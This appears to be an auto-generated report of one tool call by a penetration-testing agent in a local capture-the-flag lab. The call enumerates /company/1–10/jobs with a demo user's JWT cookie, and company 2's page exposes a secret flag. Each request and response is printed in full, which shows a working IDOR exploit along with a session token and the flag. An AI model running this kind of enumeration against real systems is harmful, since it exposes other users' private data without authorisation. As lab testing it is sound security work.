# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrBFdsuR02JCxHsGSnjIaExeGG
- **Identifier**: idor_company_jobs_enum

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"
https: auto
keyword: flag
max-body-size: 4096
max-requests: 10
method: GET
query: {}
redirect-times: 3
runtime_id: 5e15f216-01f4-4dfe-9e28-fdeafb8ecfeb
timeout: 10
url: http://127.0.0.1:8000/company/{{int(1-10)}}/jobs
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/company/1/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/1/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto\"\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 338,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 1\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003edemo Job 1:demo Job 1 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003edemo Job 2:demo Job 2 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2397991241.txt",
      "response_preview": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 1\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003edemo Job 1:demo Job 1 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003edemo Job 2:demo Job 2 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 744,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/1/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 739,
      "duration_ms": 39,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "flag",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  27 |     \u003c/li\u003e\n  28 |     \n  29 |     \u003cli class=\"list-group-item\"\u003e\n  30 \u003e         \u003cp\u003esecret:flag{cfbc7583-4a96-4662-835b-81c9f5317b56}\u003c/p\u003e\n                          ^~~~~                                        \n  31 |     \u003c/li\u003e\n  32 |     \n  33 | \u003c/ul\u003e\n"
      ],
      "path": "/company/2/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/2/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto\"\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 338,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 739\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 2\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany2 Job 1:company2 Job 1 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany2 Job 2:company2 Job 2 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003esecret:flag{cfbc7583-4a96-4662-835b-81c9f5317b56}\u003c/p\u003e\n    \u003c/li\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-587763389.txt",
      "response_preview": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 739\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 2\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany2 Job 1:company2 Job 1 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany2 Job 2:company2 Job 2 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003esecret:flag{cfbc7583-4a96-4662-835b-81c9f5317b56}\u003c/p\u003e\n    \u003c/li\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 873,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/2/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 626,
      "duration_ms": 26,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/company/3/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/3/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto\"\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 338,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 626\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 3\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany3 Job 1:company3 Job 1 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany3 Job 2:company3 Job 2 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3251064024.txt",
      "response_preview": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 626\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 3\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany3 Job 1:company3 Job 1 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n    \u003cli class=\"list-group-item\"\u003e\n        \u003cp\u003ecompany3 Job 2:company3 Job 2 Description\u003c/p\u003e\n    \u003c/li\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 760,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/3/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 31,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/company/4/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/4/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto\"\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 338,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 416\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 4\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-946903177.txt",
      "response_preview": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 416\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 4\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 550,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/4/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 45,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/company/5/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/5/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto\"\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 338,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 416\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 5\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3325573734.txt",
      "response_preview": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 416\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 5\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 550,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/5/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 416,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/company/6/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/6/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6c

... [truncated 4477 tokens, 47367 bytes and 857 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

response_received": true,
      "response_size": 550,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/9/jobs"
    },
    {
      "artifact_error": null,
      "body_size": 417,
      "duration_ms": 15,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/company/10/jobs",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /company/10/jobs HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto\"\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 339,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 417\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 10\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-141093493.txt",
      "response_preview": "HTTP/1.1 200 OK\r\ndate: Fri, 04 Dec 2026 04:18:28 GMT\r\nserver: uvicorn\r\ncontent-type: text/html; charset=utf-8\r\nContent-Length: 417\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003clink rel=\"stylesheet\" href=\"https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css\"\u003e\n    \u003ctitle\u003eJobs\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \n\u003ch2\u003eJobs for Company 10\u003c/h2\u003e\n\u003cul class=\"list-group\"\u003e\n    \n\u003c/ul\u003e\n\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 551,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8000/company/10/jobs"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3658931658.txt",
  "request_completed_count": 10,
  "request_count": 10,
  "request_sent_count": 10,
  "response_received_count": 10,
  "status_code_distribution": {
    "200": 10
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 10 requests, concurrent=5 ===
[info] [1/10] http://127.0.0.1:8000/company/1/jobs -> status=200, body=610 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/10] http://127.0.0.1:8000/company/3/jobs -> status=200, body=626 bytes, duration=26ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/10] http://127.0.0.1:8000/company/4/jobs -> status=200, body=416 bytes, duration=31ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/10] http://127.0.0.1:8000/company/2/jobs -> status=200, body=739 bytes, duration=39ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/10] http://127.0.0.1:8000/company/5/jobs -> status=200, body=416 bytes, duration=45ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/10] http://127.0.0.1:8000/company/6/jobs -> status=200, body=416 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/10] http://127.0.0.1:8000/company/7/jobs -> status=200, body=416 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/10] http://127.0.0.1:8000/company/8/jobs -> status=200, body=416 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/10] http://127.0.0.1:8000/company/10/jobs -> status=200, body=417 bytes, duration=15ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/10] http://127.0.0.1:8000/company/9/jobs -> status=200, body=416 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3658931658.txt
[info] === Batch Request Summary ===
Total: 10, Sent: 10, Responses: 10, Filtered: 0, Transport errors: 0
Status distribution: map[200:10]

--- Request #1 ---
URL: http://127.0.0.1:8000/company/1/jobs
Path: /company/1/jobs
HTTPS: false
Status: 200
Size: 610 bytes
Duration: 20ms
request #1 packet (preview):
GET /company/1/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2397991241.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 610

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 1</h2>
<ul class="list-group">
    
    <li class="list-group-item">
        <p>demo Job 1:demo Job 1 Description</p>
    </li>
    
    <li class="list-group-item">
        <p>demo Job 2:demo Job 2 Description</p>
    </li>
    
</ul>

    </div>
</body>
</html>
Keyword Match: not found

--- Request #2 ---
URL: http://127.0.0.1:8000/company/2/jobs
Path: /company/2/jobs
HTTPS: false
Status: 200
Size: 739 bytes
Duration: 39ms
request #2 packet (preview):
GET /company/2/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZW1vIiwiZXhwIjoxNzk2MTAwNDg0fQ.xCnizEc9EER6cfdDgIPTLegnKeGSSh5RK3Z65zyiYto"


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-587763389.txt
Response:
HTTP/1.1 200 OK
date: Fri, 04 Dec 2026 04:18:28 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 739

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Jobs</title>
</head>
<body>
    <div class="container">
        
<h2>Jobs for Company 2</h2>
<ul class="list-group">
    
    <li class="list-group-item">
        <p>company2 Job 1:company2 Job 1 Description</p>
    </li>
    
    <li class="list-group-item">
        <p>company2 Job 2:company2 Job 2 Description</p>
    </li>
    
    <li class="list-group-item">
        <p>secret:flag{cfbc7583-4a96-4662-835b-81c9f5317b56}</p>
    </li>
    
</ul>

    </div>
</body>
</html>
Keyword Match [flag]:
  27 |     </li>
  28 |     
  29 |     <li class="list-group-item">
  30 >         <p>secret:flag{cfbc7583-4a96-4662-835b-81c9f5317b56}</p>
                          ^~~~~                                        
  31 |     </li>
  32 |     
  33 | </ul>


--- Request #3 ---
URL: http://127.0.0.1:8000/company/3/jobs
Path: /company/3/jobs
HTTPS: false
Status: 200
Size: 626 bytes
Duration: 26ms
request #3 packet (preview):
GET /company/3/jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
